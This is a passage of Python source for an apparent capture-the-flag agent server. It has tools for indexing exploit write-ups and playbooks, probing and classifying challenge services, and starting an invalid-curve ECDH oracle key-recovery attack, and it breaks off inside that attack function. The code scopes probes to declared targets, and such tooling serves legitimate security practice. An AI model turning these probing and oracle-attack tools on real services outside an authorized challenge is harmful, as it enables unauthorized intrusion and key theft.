    """Return write-up registry counts, URLs, hashes, and categories."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        return {"ok": True, **store.writeup_registry_stats()}
    except Exception as exc:
        LOG.exception("writeup_registry_stats failed")
        return _error("registry_stats_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def rebuild_writeup_registry(limit: int = 0, dry_run: bool = False) -> dict[str, Any]:
    """Backfill the write-up registry from documents already in the database.

    Re-readable source files contribute their front-matter URL/title; other
    sources are keyed by content hash and title. URL conflicts keep the first
    owner. Idempotent; set ``limit`` to process only the first N sources.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        job_id = store.start_ingest_job(
            "rebuild_writeup_registry",
            kind="registry_backfill",
            params={"limit": limit, "dry_run": dry_run},
        )
        try:
            result = store.rebuild_writeup_registry(limit=limit, dry_run=dry_run)
        except Exception as exc:
            store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
            raise
        store.finish_ingest_job(
            job_id,
            "completed",
            total=int(result.get("sources", 0) or 0),
            processed=int(result.get("documents_scanned", 0) or 0),
            ingested=int(result.get("registered", 0) or 0),
            skipped=int(result.get("updated", 0) or 0),
        )
        result["job_id"] = job_id
        return result
    except Exception as exc:
        LOG.exception("rebuild_writeup_registry failed")
        return _error("registry_rebuild_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def reprocess_source(source_id: str, dry_run: bool = False) -> dict[str, Any]:
    """Force a configured source to re-extract and re-enter the review pipeline."""
    runtime = get_runtime()
    try:
        return reprocess_source_record(
            PlaybookStore(runtime.settings),
            source_id,
            dry_run=dry_run,
        )
    except PlaybookError as exc:
        return _error("source_reprocess_rejected", str(exc))
    except Exception as exc:
        LOG.exception("reprocess_source failed")
        return _error("source_reprocess_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def add_ingestion_source(
    value: str,
    kind: str = "",
    category: str = "",
    force_category: str = "",
    mode: str = "auto",
    limit: int = 10,
    max_repos: int = 20,
    max_repo_kb: int = 50000,
    include: str = "",
    include_scripts: bool = False,
    include_root_readme: bool = False,
    include_documents: bool = True,
    max_document_mb: int = 50,
    ocr: str = "auto",
    enabled: bool = True,
    note: str = "",
) -> dict[str, Any]:
    """Register a repository, account, URL, file, or folder for repeatable syncs.

    ``kind=auto`` treats a github.com/owner/repo URL as a repository, other
    http(s) URLs as documents, existing paths as files/folders, and a bare
    account name as a GitHub account. Existing sources are updated in place.
    """
    runtime = get_runtime()
    try:
        return add_source_record(
            PlaybookStore(runtime.settings),
            value,
            kind=kind,
            category=category,
            force_category=force_category,
            mode=mode,
            limit=limit,
            max_repos=max_repos,
            max_repo_kb=max_repo_kb,
            include=include,
            include_scripts=include_scripts,
            include_root_readme=include_root_readme,
            include_documents=include_documents,
            max_document_mb=max_document_mb,
            ocr=ocr,
            enabled=enabled,
            note=note,
        )
    except PlaybookError as exc:
        return _error("source_rejected", str(exc))
    except Exception as exc:
        LOG.exception("add_ingestion_source failed")
        return _error("source_add_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_ingestion_sources(enabled_only: bool = False) -> dict[str, Any]:
    """List persistent ingestion sources and their last sync state."""
    runtime = get_runtime()
    try:
        return list_source_records(
            PlaybookStore(runtime.settings), enabled_only=enabled_only
        )
    except Exception as exc:
        LOG.exception("list_ingestion_sources failed")
        return _error("source_list_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def remove_ingestion_source(source_id: str) -> dict[str, Any]:
    """Remove a persistent ingestion source. Existing playbooks are retained."""
    runtime = get_runtime()
    try:
        return remove_source_record(PlaybookStore(runtime.settings), source_id)
    except PlaybookError as exc:
        return _error("source_not_found", str(exc))
    except Exception as exc:
        LOG.exception("remove_ingestion_source failed")
        return _error("source_remove_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def sync_ingestion_sources(
    source_ids: list[str] | None = None,
    refresh: bool = True,
    dry_run: bool = False,
    reset: bool = False,
) -> dict[str, Any]:
    """Sync configured sources incrementally.

    Supports repositories, accounts, direct document URLs, files, and folders.
    Unchanged files are skipped through content-hash checkpoints. A sync lock
    prevents concurrent runs. ``reset=true`` forces re-extraction.
    """
    runtime = get_runtime()
    store = PlaybookStore(runtime.settings)
    job_id = store.start_ingest_job(
        "sync_ingestion_sources",
        kind="source_sync",
        params={
            "source_ids": source_ids or [], "refresh": refresh,
            "dry_run": dry_run, "reset": reset,
        },
        total=len(source_ids or []),
    )
    try:
        report = sync_source_records(
            store,
            source_ids=source_ids or [],
            refresh=refresh,
            dry_run=dry_run,
            reset=reset,
            token=runtime.settings.github_token or "",
        )
        if isinstance(report, dict):
            report["job_id"] = job_id
            totals = report.get("totals", {}) if isinstance(report.get("totals"), dict) else {}
            ingested_count = sum(
                int(totals.get(key, 0) or 0)
                for key in ("imported", "updated", "writeups", "writeups_processed")
            )
            store.finish_ingest_job(
                job_id,
                "completed" if report.get("ok", True) else "partial",
                total=int(report.get("sources_configured", 0) or 0),
                processed=int(report.get("sources_synced", 0) or 0),
                ingested=ingested_count,
                skipped=sum(int(totals.get(key, 0) or 0) for key in ("cached", "duplicates")),
                failed=int(report.get("sources_failed", 0) or len(report.get("errors", []) or [])),
                progress={"results": len(report.get("results", []) or [])},
            )
        return report
    except PlaybookError as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        return _error("source_sync_rejected", str(exc))
    except Exception as exc:
        store.finish_ingest_job(job_id, "failed", failed=1, error=str(exc)[:500])
        LOG.exception("sync_ingestion_sources failed")
        return _error("source_sync_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def github_ingestion_status(limit: int = 10) -> dict[str, Any]:
    """Summarize ingestion reports, checkpoints, formats, and recent errors.

    Shows what was imported, cached, rejected, or skipped, plus static snippet
    validation counts. Checkpoints make incremental re-runs safe.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        result = ingestion_status_report(
            store,
            limit=max(1, min(int(limit), 50)),
        )
        try:
            result["sources"] = list_source_records(store)
        except Exception as exc:  # noqa: BLE001
            result["sources_error"] = str(exc)
        return result
    except Exception as exc:
        LOG.exception("github_ingestion_status failed")
        return _error("ingestion_status_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def learn_from_solve(
    challenge_id: str,
    run_id: str = "",
    evidence: str = "",
    techniques: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    """Capture a solved challenge as reusable, flag-free knowledge.

    Creates or updates one playbook per successful technique, preserves the
    challenge/run evidence, and marks the record ``partially_verified`` because
    a single solve is not a general reproduction.

    ``techniques`` accepts explicit technique specs, for example
    ``[{"name": "revive-after-free UAF", "description": "...",
    "signals": [...], "steps": [{"title": "...", "action": "..."}]}]``.
    When omitted, primitives recorded on findings are converted automatically.
    """
    runtime = get_runtime()
    try:
        return learn_from_solve_record(
            PlaybookStore(runtime.settings),
            runtime.db,
            challenge_id,
            run_id=run_id,
            evidence=evidence,
            techniques=techniques,
        )
    except Exception as exc:
        LOG.exception("learn_from_solve failed")
        return _error("learning_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def search_knowledge(
    query: str = "",
    category: str = "",
    kind: str = "",
    limit: int = 10,
    filters: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Search playbooks and indexed write-up sections with flag redaction.

    Optional ``filters`` restrict results by metadata, e.g.
    ``{"difficulty":"hard","protections":["NX","PIE"],"required_tools":["gdb"],
    "source_type":"verified_writeup","verified":true,"technique":"ret2libc"}``.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        docs = store.search(
            query, category=category, kind=kind, limit=limit, filters=filters
        )
        results = []
        for doc in docs:
            results.append(
                {
                    "doc_id": doc["doc_id"],
                    "title": doc["title"],
                    "category": doc["category"],
                    "kind": doc["kind"],
                    "source": doc["source"],
                    "body": redact_flags(doc.get("body", "")[:4000]),
                    "metadata": doc.get("metadata", {}),
                }
            )
        return {
            "ok": True,
            "query": query,
            "count": len(results),
            "stats": store.stats(),
            "results": results,
        }
    except Exception as exc:
        LOG.exception("search_knowledge failed")
        return _error("search_failed", str(exc))


@mcp.tool()
def retrieve_playbooks(
    query: str = "",
    category: str = "",
    limit: int = 5,
    multi_query: bool = True,
    variants: list[str] | None = None,
    challenge_id: str = "",
    filters: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Return full playbooks, including phases, for a challenge description.

    With ``multi_query=true`` a cross-category fallback plus alternate query
    views expand the result tail, and related techniques are appended with
    explanations. Pass ``challenge_id`` to attach same-challenge dead ends.
    ``filters`` applies structured metadata filters (difficulty, architecture,
    protections, required_tools, source_type, verified, technique, ...).
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        docs = (
            store.search_multi(
                query, category=category, kind="playbook", limit=limit,
                variants=variants or [], include_related=True, filters=filters,
            )
            if multi_query
            else store.search(
                query, category=category, kind="playbook", limit=limit, filters=filters
            )
        )
        playbooks = []
        for doc in docs:
            playbook_id = doc["doc_id"].split(":", 1)[-1]
            playbook = store.get_playbook(playbook_id)
            if playbook:
                playbooks.append(
                    {
                        "doc_id": doc["doc_id"],
                        "source": doc["source"],
                        "playbook": playbook,
                        "match_explanation": doc.get("match_explanation", ""),
                        "rrf_score": doc.get("rrf_score", 0.0),
                    }
                )
        result: dict[str, Any] = {
            "ok": True,
            "query": query,
            "count": len(playbooks),
            "playbooks": playbooks,
        }
        if challenge_id:
            dead_ends = store.check_dead_ends(
                challenge_id,
                description=query,
                category=category,
                include_other_challenges=False,
                limit=5,
            )
            result["known_dead_ends"] = dead_ends["matches"]
            result["dead_end_warnings"] = dead_ends["warnings"]
            result["dead_end"] = dead_ends["dead_end"]
        return result
    except Exception as exc:
        LOG.exception("retrieve_playbooks failed")
        return _error("retrieval_failed", str(exc))


@mcp.tool()
def list_knowledge(kind: str = "", category: str = "", limit: int = 50) -> dict[str, Any]:
    """List indexed documents and show knowledge-base counts by category."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        documents = store.list_documents(kind=kind, category=category, limit=limit)
        return {
            "ok": True,
            "count": len(documents),
            "stats": store.stats(),
            "documents": documents,
        }
    except Exception as exc:
        LOG.exception("list_knowledge failed")
        return _error("list_failed", str(exc))


@mcp.tool()
def ingest_playbook(
    playbook: dict | None = None,
    path: str = "",
    compact: bool = True,
) -> dict[str, Any]:
    """Store and index a structured playbook from JSON data or a file path.

    ``compact=true`` (default) returns an acknowledgement with the id,
    validation status, quality flags, and step count instead of echoing the
    entire stored record. Set ``compact=false`` when the caller needs the
    normalized playbook.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        if path:
            saved = store.ingest_playbook(path)
        elif playbook:
            saved = store.save_playbook(playbook)
        else:
            return _error("missing_playbook", "Provide playbook=... or path=...")
        if compact:
            summary = {
                "id": saved.get("id", ""),
                "name": saved.get("name", ""),
                "category": saved.get("category", ""),
                "subcategory": saved.get("subcategory", ""),
                "validation_status": saved.get("validation_status", ""),
                "quality_flags": saved.get("quality_flags", []),
                "steps": len(saved.get("steps") or []),
                "success_count": saved.get("success_count", 0),
                "path": saved.get("_path", ""),
            }
            return {"ok": True, "playbook": summary, "compact": True}
        return {"ok": True, "playbook": saved, "compact": False}
    except PlaybookError as exc:
        return _error("invalid_playbook", str(exc))
    except Exception as exc:
        LOG.exception("ingest_playbook failed")
        return _error("ingest_failed", str(exc))


@mcp.tool()
def ingest_writeup(
    path: str,
    category: str = "",
    url: str = "",
    dedupe: bool = True,
) -> dict[str, Any]:
    """Chunk and index a Markdown write-up for retrieval.

    The registry deduplicates by canonical URL and content hash, so ingesting
    the same write-up from another path or re-running a sync does not create a
    second copy. Use ``category="auto"`` to classify from the body, or leave it
    empty to use front-matter ``category`` / parent folder / the classifier.
    Returns ``status`` (``ingested``, ``updated``, ``duplicate_url``, or
    ``duplicate_hash``) and the registry row.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        job_id = store.start_ingest_job(
            "ingest_writeup",
            kind="writeup",
            params={"path": path, "category": category, "dedupe": dedupe},
            total=1,
        )
        try:
            result = store.ingest_writeup_detailed(
                path, category=category, url=url, dedupe=dedupe, job_id=job_id
            )
        except Exception:
            store.finish_ingest_job(job_id, "failed", failed=1, error="ingest exception")
            raise
        ingested = len(result.get("chunks") or [])
        store.finish_ingest_job(
            job_id,
            "completed" if not result.get("duplicate") else "completed",
            processed=1,
            ingested=1 if ingested else 0,
            skipped=1 if result.get("duplicate") else 0,
        )
        return {
            "ok": True,
            "path": path,
            "status": result.get("status", "ingested"),
            "duplicate": bool(result.get("duplicate")),
            "duplicate_of": result.get("duplicate_of"),
            "chunks": ingested,
            "sections": result.get("chunks") or [],
            "category": result.get("category", ""),
            "registry": result.get("registry"),
            "job_id": job_id,
        }
    except PlaybookError as exc:
        return _error("invalid_writeup", str(exc))
    except Exception as exc:
        LOG.exception("ingest_writeup failed")
        return _error("ingest_failed", str(exc))


@mcp.tool()
def ingest_writeup_batch(
    paths: list[str] | None = None,
    folder: str = "",
    category: str = "",
    recursive: bool = True,
    limit: int = 0,
    dedupe: bool = True,
) -> dict[str, Any]:
    """Index one or more Markdown write-ups, or a folder, for retrieval.

    This is the batch companion to ``ingest_writeup``. It is useful for
    note repositories whose files do not produce a quality playbook but
    should still be searchable. Duplicate URLs/content hashes are skipped and
    reported rather than re-indexed; ``category="auto"`` classifies each file.
    Progress is tracked as an ingest job (see ``list_ingest_jobs``).
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        allowed = {".md", ".markdown", ".txt"}
        candidates: list[Path] = []
        if folder:
            root = Path(folder).expanduser().resolve()
            if not root.is_dir():
                return _error("invalid_folder", f"folder not found: {root}")
            if recursive:
                candidates.extend(path for path in root.rglob("*") if path.is_file())
            else:
                candidates.extend(path for path in root.iterdir() if path.is_file())
        for item in paths or []:
            candidates.append(Path(item).expanduser().resolve())
        unique: list[Path] = []
        seen: set[str] = set()
        for path in candidates:
            if path.suffix.lower() not in allowed or not path.is_file():
                continue
            key = str(path)
            if key in seen:
                continue
            seen.add(key)
            unique.append(path)
        if limit and int(limit) > 0:
            unique = unique[: min(int(limit), 5000)]
        if not unique:
            return _error("no_writeups", "No .md/.markdown/.txt files found")

        job_id = store.start_ingest_job(
            "ingest_writeup_batch",
            kind="writeup_batch",
            params={
                "paths": [str(item) for item in (paths or [])][:200],
                "folder": folder,
                "category": category,
                "recursive": recursive,
                "limit": limit,
                "dedupe": dedupe,
            },
            total=len(unique),
        )
        ingested: list[dict[str, Any]] = []
        duplicates: list[dict[str, Any]] = []
        failed: list[dict[str, Any]] = []
        chunks = 0
        processed = 0
        try:
            for path in unique:
                processed += 1
                try:
                    result = store.ingest_writeup_detailed(
                        path, category=category, dedupe=dedupe, job_id=job_id
                    )
                except Exception as exc:  # noqa: BLE001
                    failed.append({"path": str(path), "error": str(exc)})
                else:
                    if result.get("duplicate"):
                        duplicate = result.get("duplicate_of") or {}
                        duplicates.append({
                            "path": str(path),
                            "status": result.get("status", "duplicate"),
                            "duplicate_of": duplicate.get("source", ""),
                            "title": duplicate.get("title", ""),
                        })
                    else:
                        count = len(result.get("chunks") or [])
                        chunks += count
                        ingested.append({
                            "path": str(path),
                            "chunks": count,
                            "status": result.get("status", "ingested"),
                            "category": result.get("category", ""),
                        })
                if processed % 5 == 0 or processed == len(unique):
                    store.update_ingest_job(
                        job_id,
                        processed=processed,
                        ingested=len(ingested),
                        skipped=len(duplicates),
                        failed=len(failed),
                        progress={
                            "processed": processed,
                            "ingested": len(ingested),
                            "duplicates": len(duplicates),
                            "failed": len(failed),
                        },
                    )
        except Exception as exc:  # noqa: BLE001
            store.finish_ingest_job(
                job_id, "failed", processed=processed, ingested=len(ingested),
                skipped=len(duplicates), failed=len(failed), error=str(exc)[:500],
            )
            raise
        store.finish_ingest_job(
            job_id,
            "completed" if not failed else "partial",
            processed=processed,
            ingested=len(ingested),
            skipped=len(duplicates),
            failed=len(failed),
        )
        return {
            "ok": not failed,
            "count": len(unique),
            "ingested": len(ingested),
            "skipped": len(duplicates),
            "chunks": chunks,
            "results": ingested[:50],
            "duplicates": duplicates[:50],
            "failed": failed[:50],
            "job_id": job_id,
        }
    except PlaybookError as exc:
        return _error("invalid_writeup", str(exc))
    except Exception as exc:
        LOG.exception("ingest_writeup_batch failed")
        return _error("ingest_failed", str(exc))


@mcp.tool()
def sync_skills(force: bool = False) -> dict[str, Any]:
    """Sync skills/*.md into the knowledge DB and return active counts."""
    runtime = get_runtime()
    try:
        skill_store = SkillStore(runtime.settings)
        changed = skill_store.sync(force=force)
        with skill_store.store._connect() as conn:
            indexed = conn.execute(
                "SELECT COUNT(*) FROM documents WHERE kind = 'skill'"
            ).fetchone()[0]
            active = conn.execute(
                "SELECT COUNT(*) FROM documents WHERE kind = 'skill' "
                "AND json_extract(metadata_json, '$.auto') = 1 "
                "AND json_extract(metadata_json, '$.trusted') = 1"
            ).fetchone()[0]
        return {"ok": True, "changed": changed, "indexed": indexed, "active": active}
    except Exception as exc:
        LOG.exception("sync_skills failed")
        return _error("sync_failed", str(exc))


@mcp.tool()
def prune_missing(dry_run: bool = True, confirm: bool = False) -> dict[str, Any]:
    """Report or delete indexed documents whose source file is gone."""
    if not dry_run and not confirm:
        return _error(
            "confirmation_required",
            "confirm=true is required to delete; the default is dry_run=true",
        )
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        removed = store.prune_missing(dry_run=dry_run)
        return {"ok": True, "dry_run": dry_run, "removed": removed}
    except Exception as exc:
        LOG.exception("prune_missing failed")
        return _error("prune_failed", str(exc))


@mcp.tool()
def list_playbooks(category: str = "", limit: int = 50) -> dict[str, Any]:
    """List stored playbooks and their success/failure counts."""
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        items = store.list_playbooks(category=category, limit=limit)
        return {"ok": True, "count": len(items), "playbooks": items}
    except Exception as exc:
        return _error("list_failed", str(exc))


@mcp.tool()
def search_playbooks(
    query: str = "",
    category: str = "",
    kind: str = "",
    limit: int = 5,
    multi_query: bool = False,
    variants: list[str] | None = None,
    compact: bool = True,
    filters: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Search playbooks and write-up sections by evidence or keywords.

    Default is the fast hybrid FTS lookup. Set ``multi_query=true`` for a
    cross-category fallback, weighted-RRF alternate views, and related
    techniques with per-result explanations.

    ``compact=true`` (default) returns only the fields needed to rank and pick
    a result, plus a short snippet. Set ``compact=false`` for the full body and
    metadata; the full record can be many thousands of tokens.
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        docs = (
            store.search_multi(
                query, category=category, kind=kind, limit=limit,
                variants=variants or [], include_related=True, filters=filters,
            )
            if multi_query
            else store.search(
                query, category=category, kind=kind, limit=limit, filters=filters
            )
        )
        results = []
        for doc in docs:
            body = redact_flags(doc.get("body", ""))
            metadata = doc.get("metadata", {}) or {}
            if compact:
                validation = str(
                    (metadata.get("verification") or {}).get("status")
                    or metadata.get("validation_status")
                    or "unknown"
                )
                results.append(
                    {
                        "doc_id": doc["doc_id"],
                        "title": doc["title"],
                        "category": doc["category"],
                        "kind": doc["kind"],
                        "validation": validation,
                        "success_count": int(metadata.get("success_count") or 0),
                        "snippet": body[:400],
                        "match_explanation": doc.get("match_explanation", ""),
                        "rrf_score": doc.get("rrf_score", 0.0),
                    }
                )
            else:
                results.append(
                    {
                        "doc_id": doc["doc_id"],
                        "title": doc["title"],
                        "category": doc["category"],
                        "kind": doc["kind"],
                        "source": doc["source"],
                        "body": body[:4000],
                        "metadata": metadata,
                        "match_explanation": doc.get("match_explanation", ""),
                        "rrf_score": doc.get("rrf_score", 0.0),
                    }
                )
        return {
            "ok": True,
            "query": query,
            "count": len(results),
            "compact": compact,
            "results": results,
        }
    except Exception as exc:
        LOG.exception("search_playbooks failed")
        return _error("search_failed", str(exc))


def _scope_endpoint(challenge: dict, parsed, allow_unlisted: bool) -> None:
    """Reject a host that is not the challenge's declared target."""
    target = str(challenge.get("target") or "").strip()
    if not target:
        if not allow_unlisted:
            raise ValueError(
                "challenge has no target; pass allow_unlisted=true to probe an explicit host"
            )
        return
    declared = parse_target(target)
    if declared is None:
        return
    if parsed.host.lower() != declared.host.lower() and not allow_unlisted:
        raise ValueError(
            f"host {parsed.host!r} is outside the challenge target {declared.host!r}; "
            "pass allow_unlisted=true for an explicitly authorized host"
        )


def _resolve_service_target(
    challenge: dict,
    host: str = "",
    port: int = 0,
    tls: bool | None = None,
    allow_unlisted: bool = False,
):
    raw_target = host or str(challenge.get("target") or "")
    if not raw_target:
        raise ValueError("Provide host=... or set a challenge target.")
    if host and port and "://" not in host and host.count(":") == 0:
        raw_target = f"{host}:{int(port)}"
    parsed = parse_target(raw_target)
    if parsed is None:
        raise ValueError(f"Could not parse target: {raw_target!r}")
    if tls is not None:
        parsed.tls = bool(tls)
    _scope_endpoint(challenge, parsed, allow_unlisted)
    return parsed


@mcp.tool()
def probe_target(
    challenge_id: str,
    host: str = "",
    port: int = 0,
    tls: bool | None = None,
    commands: list[str] | None = None,
    timeout_seconds: float = 10.0,
    allow_unlisted: bool = False,
    send_first: bool = False,
    first_command: str = '{"cmd":"help"}',
    banner_timeout_seconds: float = 0.0,
    retries: int = 0,
) -> dict[str, Any]:
    """Read a TCP/TLS service opening line and its free commands, with a cost model.

    Use this before an autonomous run on a network challenge. It connects to
    the declared target (or an explicit authorized host), reads the banner and
    `help`/`status`, and returns a paced quota estimate. It never sends a
    quota-consuming `file`/`encrypt` request.

    Set ``send_first=true`` for request-driven protocols that print no banner
    until the client speaks (for example an ECDH desk that only answers after
    ``{"cmd":"help"}``). ``banner_timeout_seconds`` bounds a silent banner read
    before the free commands are sent.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        raw_target = host or str(challenge.get("target") or "")
        if not raw_target:
            return _error("missing_target", "Provide host=... or set a challenge target.")
        if host and port and "://" not in host and host.count(":") == 0:
            raw_target = f"{host}:{int(port)}"
        parsed = parse_target(raw_target)
        if parsed is None:
            return _error("invalid_target", f"Could not parse target: {raw_target!r}")
        if tls is not None:
            parsed.tls = bool(tls)
        _scope_endpoint(challenge, parsed, allow_unlisted)
        probe_commands = commands
        if send_first and probe_commands is None:
            probe_commands = ["status"]
        probe = probe_endpoint(
            parsed.host,
            parsed.port,
            tls=parsed.tls,
            timeout=max(1.0, min(60.0, float(timeout_seconds))),
            commands=probe_commands,
            send_first=[first_command] if send_first else None,
            banner_timeout=(
                max(0.5, min(30.0, float(banner_timeout_seconds)))
                if banner_timeout_seconds
                else None
            ),
            retries=max(0, min(5, int(retries))),
        )
        banner = probe["banner"]
        cost = banner.get("cost")
        cost_dict = cost.as_dict() if cost else {}
        # Store the banner/help as evidence without leaking it as a candidate.
        runtime.db.add_finding(
            challenge_id,
            kind="service_banner",
            value=f"{parsed.host}:{parsed.port}",
            source="probe_target",
            confidence=0.9,
            metadata={
                "banner": probe["banner_text"][:8000],
                "cipher": banner.get("cipher", ""),
                "filed_as": banner.get("filed_as", ""),
                "commands": banner.get("commands", []),
                "oracle_like": banner.get("oracle_like", False),
                "protocol": probe.get("protocol", "unknown"),
                "banner_absent": probe.get("banner_absent", False),
                "send_first": bool(send_first),
            },
        )
        for name, response in (probe.get("responses") or {}).items():
            runtime.db.add_finding(
                challenge_id,
                kind=f"service_{name}",
                value=str(name),
                source="probe_target",
                confidence=0.8,
                metadata={"response": response},
            )
        protocol = probe.get("protocol", "unknown")
        if protocol == "http_fallback":
            health = check_target(
                parsed,
                timeout=max(1.0, min(30.0, float(timeout_seconds))),
                attempts=1,
                send_first=first_command if send_first else "",
            ).as_dict()
            return {
                "ok": False,
                "error": {
                    "code": "endpoint_unhealthy",
                    "message": "The port answered with an HTTP/proxy fallback, not the challenge protocol.",
                    "hint": health.get("hint", ""),
                },
                "challenge_id": challenge_id,
                "endpoint": parsed.normalized,
                "protocol": protocol,
                "banner_text": probe["banner_text"][:8_000],
                "health": health,
            }
        next_step = "Inspect the banner/responses and choose a protocol technique."
        if protocol == "ecdh_confirmation_oracle":
            next_step = (
                "ECDH confirmation oracle detected. Run ecdh_oracle_attack("
                "challenge_id, allow_network=true) to recover residues and submit "
                "the static key, or tag_search(...) first if the confirmation tag "
                "is unknown."
            )
        elif protocol == "aes_ecb_oracle" or banner.get("oracle_like"):
            next_step = (
                "crypto.ecb_oracle is applicable; run it with network enabled, or "
                "call run_skill('ecb-byte-at-a-time', challenge_id) for a manual pass."
            )
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "endpoint": parsed.normalized,
            "protocol": protocol,
            "banner_absent": probe.get("banner_absent", False),
            "send_first": bool(send_first),
            "banner_text": probe["banner_text"][:20_000],
            "banner": {
                key: banner.get(key)
                for key in (
                    "cipher",
                    "filed_as",
                    "commands",
                    "max_note",
                    "budget",
                    "budget_unit",
                    "first_nonce",
                    "oracle_like",
                    "free_commands",
                )
            },
            "responses": probe.get("responses", {}),
            "cost_model": cost_dict,
            "elapsed_seconds": probe.get("elapsed_seconds", 0),
            "next": next_step,
        }
    except Exception as exc:
        LOG.exception("probe_target failed")
        return _error("probe_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def service_classify(
    challenge_id: str,
    host: str = "",
    port: int = 0,
    tls: bool | None = None,
    send_first: bool = True,
    first_command: str = '{"cmd":"help"}',
    timeout_seconds: float = 10.0,
    allow_unlisted: bool = False,
) -> dict[str, Any]:
    """Classify a target protocol without assuming a banner.

    Sends ``first_command`` when ``send_first=true``, reads the response, then
    probes the free ``help``/``status`` commands. It classifies ECDH
    confirmation desks, AES-ECB oracle services, generic JSON-line protocols,
    and HTTP/proxy fallbacks, and stores the result as evidence.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        parsed = _resolve_service_target(challenge, host, port, tls, allow_unlisted)
        timeout = max(1.0, min(60.0, float(timeout_seconds)))
        health = check_target(
            parsed,
            timeout=timeout,
            attempts=1,
            send_first=first_command if send_first else "",
        ).as_dict()
        probe = probe_endpoint(
            parsed.host,
            parsed.port,
            tls=parsed.tls,
            timeout=timeout,
            commands=["status"] if send_first else ["help", "status"],
            send_first=[first_command] if send_first else None,
            banner_timeout=None if send_first else min(2.0, timeout),
        )
        protocol = probe.get("protocol") or health.get("classification") or "unknown"
        runtime.db.add_finding(
            challenge_id,
            kind="service_protocol",
            value=protocol,
            source="service_classify",
            confidence=0.85,
            metadata={
                "endpoint": parsed.normalized,
                "protocol": protocol,
                "health": health,
                "banner": probe.get("banner_text", "")[:4000],
                "responses": probe.get("responses", {}),
            },
        )
        next_step = "Inspect the responses and choose a technique."
        if protocol == "ecdh_confirmation_oracle":
            next_step = (
                "Run tag_search(...) if the confirmation tag is unknown, then "
                "ecdh_oracle_attack(..., allow_network=true)."
            )
        elif protocol == "aes_ecb_oracle":
            next_step = "Run crypto.ecb_oracle or run_skill('ecb-byte-at-a-time')."
        elif protocol == "http_fallback":
            next_step = (
                "The instance is behind an HTTP/proxy fallback. Back off and "
                "request a fresh instance instead of reconnecting."
            )
        return {
            "ok": protocol != "http_fallback",
            "challenge_id": challenge_id,
            "endpoint": parsed.normalized,
            "protocol": protocol,
            "health": health,
            "banner_text": probe.get("banner_text", "")[:20_000],
            "responses": probe.get("responses", {}),
            "next": next_step,
        }
    except Exception as exc:
        LOG.exception("service_classify failed")
        return _error("service_classify_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def target_health(
    challenge_id: str,
    host: str = "",
    port: int = 0,
    tls: bool | None = None,
    attempts: int = 2,
    timeout_seconds: float = 5.0,
    send_first: bool = True,
    allow_unlisted: bool = False,
) -> dict[str, Any]:
    """Check whether an authorized target is healthy or a proxy fallback.

    Detects HTTP 4xx/5xx fallbacks, DNS/TLS/refused/timeout states, and returns
    a recommended exponential backoff. Use it before retrying a metered
    instance that suddenly started answering like a web server.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        parsed = _resolve_service_target(challenge, host, port, tls, allow_unlisted)
        health = check_target(
            parsed,
            timeout=max(1.0, min(60.0, float(timeout_seconds))),
            attempts=max(1, min(5, int(attempts))),
            send_first='{"cmd":"help"}' if send_first else "",
        )
        runtime.db.add_finding(
            challenge_id,
            kind="target_health",
            value=health.status,
            source="target_health",
            confidence=0.9,
            metadata=health.as_dict(),
        )
        return {"challenge_id": challenge_id, **health.as_dict()}
    except Exception as exc:
        LOG.exception("target_health failed")
        return _error("target_health_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def ecdh_oracle_attack(
    challenge_id: str,
    points_path: str = "",
    tag_hex: str = "",
    words: str = "",
    wordlist_path: str = "",
    masks: list[str] | None = None,
    max_queries: int = 40,
    prime_limit: int = 173,
    timeout_seconds: float = 300.0,
    tag_search_seconds: float = 60.0,
    allow_network: bool = False,
    allow_unlisted: bool = False,
) -> dict[str, Any]:
    """Run the invalid-curve ECDH confirmation-oracle attack end to end.

    Parses the curve from the desk's ``help``, searches for the confirmation
    tag (unless ``tag_hex`` is supplied), builds small-order invalid-curve
    points with Sage, recovers ``d mod r`` residues, CRTs the static key,
    calls ``settle``, and records the service acceptance when the flag is
    returned.
    """
    runtime = get_runtime()
    try:
        if not allow_network and not runtime.settings.allow_network:
            return _error(
                "network_not_allowed",
                "ecdh_oracle_attack requires allow_network=true for the authorized target.",
            )
        challenge = _challenge(runtime.db, challenge_id)
        parsed = _resolve_service_target(challenge, allow_unlisted=allow_unlisted)
        workspace = Path(challenge["workspace"])
        workspace.mkdir(parents=True, exist_ok=True)
        cache = Path(points_path) if points_path else workspace / "ecdh_points.json"
